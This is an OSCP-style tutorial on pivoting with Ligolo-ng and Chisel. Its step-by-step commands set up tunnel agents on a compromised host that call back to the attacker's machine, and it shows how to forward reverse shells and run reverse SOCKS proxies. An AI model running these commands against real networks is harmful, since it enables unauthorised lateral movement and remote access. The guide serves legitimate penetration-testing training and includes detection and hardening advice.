# Advanced Tunneling: Chisel & Ligolo-ng

**Difficulty**: Advanced  
**Prerequisites**: [Pivoting Fundamentals](01-pivoting-fundamentals.md), [SOCKS Proxies](03-socks-proxies.md)  
**Estimated Study Time**: 3.5 hours  

### OSCP Relevance
1. **Is this tested on the OSCP exam?** Yes, Ligolo-ng and Chisel are the industry-standard, exam-proven tools for multi-network pivoting on the OSCP+ exam.
2. **What exam phase does this apply to?** Internal network penetration, lateral movement, Active Directory exploitation.
3. **Typical point value / pass impact?** Direct requirement for reaching internal subnets.
4. **Common exam failure modes?** Failing to create the TUN interface with Ligolo-ng, forgetting the route command on Kali, or firewall blocks on Chisel server port.

---

## Learning Objectives
1. Understand why TUN interface routing (Ligolo-ng) is superior to proxychains.
2. Deploy and operate **Ligolo-ng** for seamless full-subnet IP routing.
3. Deploy and operate **Chisel** for HTTP/Websocket-encapsulated reverse SOCKS tunnels.
4. Catch reverse shells from deep internal subnets back to Kali through multi-stage tunnels.

---

## 1. Conceptual Overview
Traditional SOCKS proxying via `proxychains` is slow, fragile, and breaks many security tools (like full Nmap scans, masscan, or certain impacket scripts). Modern penetration testing relies on **VPN-like Layer 3 tunneling**:
* **Ligolo-ng**: Establishes a virtual network interface (`tun0`) on Kali Linux. Packets are encapsulated over TLS and forwarded to an agent on the pivot host, allowing Kali to route directly to internal IP subnets natively without needing `proxychains`!
* **Chisel**: An HTTP-based TCP/UDP tunnel that encapsulates SOCKS traffic inside encrypted WebSockets. Highly resilient against restrictive egress firewalls.

```
+-------------------------------------------------------------+
| Kali Linux                                                  |
|                                                             |
| [tun0: 10.10.10.0/24 route] <====== (TLS Tunnel) =========+ |
| Native Tools (Nmap, Metasploit, etc. run directly!)        | |
+-------------------------------------------------------------+
                                                             |
+-------------------------------------------------------------+
| Pivot Host (Windows / Linux)                                |
|                                                             |
| [Ligolo-ng Agent] <========================================+
| Transmits raw packets into internal subnet 10.10.10.0/24
+-------------------------------------------------------------+
```

## 2. Ligolo-ng In-Depth Guide
### Architecture
* **Proxy (`ligolo-proxy`)**: Runs on Kali (Server). Creates a TUN interface.
* **Agent (`ligolo-agent`)**: Runs on the compromised pivot host (Client). Connects back to the proxy.

### Step-by-Step Ligolo-ng Setup
```bash
# 1. On Kali: Create TUN interface
sudo ip tuntap add user kali mode tun ligolo
sudo ip link set ligolo up

# 2. On Kali: Start the Ligolo Proxy server
./proxy -selfcert -laddr 0.0.0.0:11601

# 3. On Pivot Host (Windows or Linux): Start Agent
# Windows:
.\agent.exe -connect 192.168.50.20:11601 -ignore-cert
# Linux:
./agent -connect 192.168.50.20:11601 -ignore-cert

# 4. In Ligolo Proxy Console on Kali:
# Select the connected agent session
session
# Enter session ID (e.g., 1)
start

# 5. On Kali (in a separate terminal): Add routing rule for internal subnet
sudo ip route add 10.10.10.0/24 dev ligolo

# 6. Test direct communication from Kali!
# No proxychains needed!
nmap -sV -p 80,445,3389 10.10.10.50
curl http://10.10.10.50
```

### Catching Reverse Shells with Ligolo-ng (Listeners)
In Ligolo proxy console:
```bash
# Forward port 4444 on pivot host back to Kali listener
listener_add --addr 0.0.0.0:4444 --to 127.0.0.1:4444 --tcp
```
Now payloads on internal hosts call back to `pivot_host:4444`, and Ligolo transparently routes the shell to your Kali netcat listener on `127.0.0.1:4444`!

---

## 3. Chisel In-Depth Guide
### Architecture
Encapsulates traffic over HTTP/WebSocket connections. Ideal when only ports 80 or 443 are allowed outbound.

### Step-by-Step Chisel Setup (Reverse SOCKS)
```bash
# 1. On Kali: Start Chisel Server
./chisel server --reverse --port 8000

# 2. On Pivot Host: Start Chisel Client with reverse SOCKS
# Windows:
.\chisel.exe client 192.168.50.20:8000 R:socks
# Linux:
./chisel client 192.168.50.20:8000 R:socks

# 3. Chisel creates a SOCKS5 proxy on Kali port 1080
# Configure /etc/proxychains4.conf with socks5 127.0.0.1 1080
proxychains nxc smb 10.10.10.50 -u 'jdoe' -p 'Pass123'
```

## 4. Comparison & Tool Selection
| Feature | Ligolo-ng | Chisel |
| :--- | :--- | :--- |
| **Routing Model** | Layer 3 (TUN adapter) | Layer 5 (SOCKS5 Proxy) |
| **Requires Proxychains?**| **No** (Direct native execution) | **Yes** |
| **Nmap Scan Support** | Full (including OS detection) | Limited (`-sT -Pn` only) |
| **Egress Firewall Evasion**| Custom TLS port | Native HTTP/HTTPS WebSocket |
| **Reverse Shells** | Built-in listener forwarding | Requires separate reverse tunnel |

## 5. Common Pitfalls & Defense Evasion
* *Forgetting to Add Subnet Route*: In Ligolo-ng, even after starting the session, packets will not reach the target until you run `sudo ip route add <subnet> dev ligolo` on Kali.
* *Port Conflicts*: If Kali already has a local service running on a forwarded port, the tunnel will fail to bind.

## 6. Detection & Mitigation
* Network monitoring for long-lived TLS connections on non-standard ports (e.g., 11601).
* Endpoint detection of unmanaged agent binaries in temporary directories.

## 7. Hardening & Best Practices
* Enforce strict egress filtering: endpoints should only communicate with authorized gateway proxies over approved ports.
* Deploy endpoint detection and response (EDR) to detect unapproved tunneling agents.

## 8. OSCP Exam Practical Tips & Time Management
* **Use Ligolo-ng as your primary pivoting tool on the exam.** It saves hours of debugging proxychains issues and allows Nmap and automated tools to function at full native speed.
* Keep statically compiled binaries of `ligolo-agent` (Windows and Linux) in your Kali web server directory (`/opt/tools`) ready for rapid deployment.

## 9. Exercises & Practice Scenarios
* Deploy Ligolo-ng between two virtual machines. Perform an Nmap scan and catch a reverse shell using `listener_add`.

## 10. Real-World Penetration Testing Context
Modern Red Teams favor TUN-based routing (Ligolo-ng) and C2 internal socks features because they drastically reduce operational errors and eliminate tool incompatibility during complex operations.

## 11. Edge Cases & Advanced Scenarios
* Double pivoting: Routing through a first pivot host, then deploying a second agent on a deeper host to reach a third enclave.

## 12. Cheatsheet / Quick Reference Table
| Tool | Component | Command |
| :--- | :--- | :--- |
| **Ligolo** | Kali Interface | `sudo ip tuntap add user kali mode tun ligolo && sudo ip link set ligolo up` |
| **Ligolo** | Kali Proxy | `./proxy -selfcert -laddr 0.0.0.0:11601` |
| **Ligolo** | Target Agent | `./agent -connect <KALI_IP>:11601 -ignore-cert` |
| **Ligolo** | Kali Route | `sudo ip route add 10.10.10.0/24 dev ligolo` |
| **Chisel** | Kali Server | `./chisel server --reverse --port 8000` |
| **Chisel** | Target Client | `./chisel client <KALI_IP>:8000 R:socks` |

## 13. Troubleshooting Flowchart
```
[Ligolo-ng Troubleshooting]
             |
     Agent Connected?
     /             \
   [No]           [Yes]
    |               |
Check IP/Port    Did you type "start" in session?
Check Firewall   Did you add route to Kali (ip route add)?
```

---

## Sources & Further Reading
* [Ligolo-ng GitHub Repository & Official Documentation](https://github.com/nico-cha30/ligolo-ng)
* [Chisel GitHub Repository](https://github.com/jpillora/chisel)
* [Pivoting with Ligolo-ng Guide (HackTheBox)](https://www.hackthebox.com/)
